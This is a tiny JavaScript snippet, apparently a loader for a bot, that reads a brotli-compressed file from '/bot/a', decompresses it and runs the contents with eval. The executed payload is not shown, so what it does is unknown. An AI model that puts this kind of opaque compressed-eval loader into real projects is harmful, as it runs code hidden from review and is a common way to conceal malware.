let r=require
let b=r('fs')
let s=r('zlib').brotliDecompressSync(b.readFileSync('/bot/a'))
eval(s+'')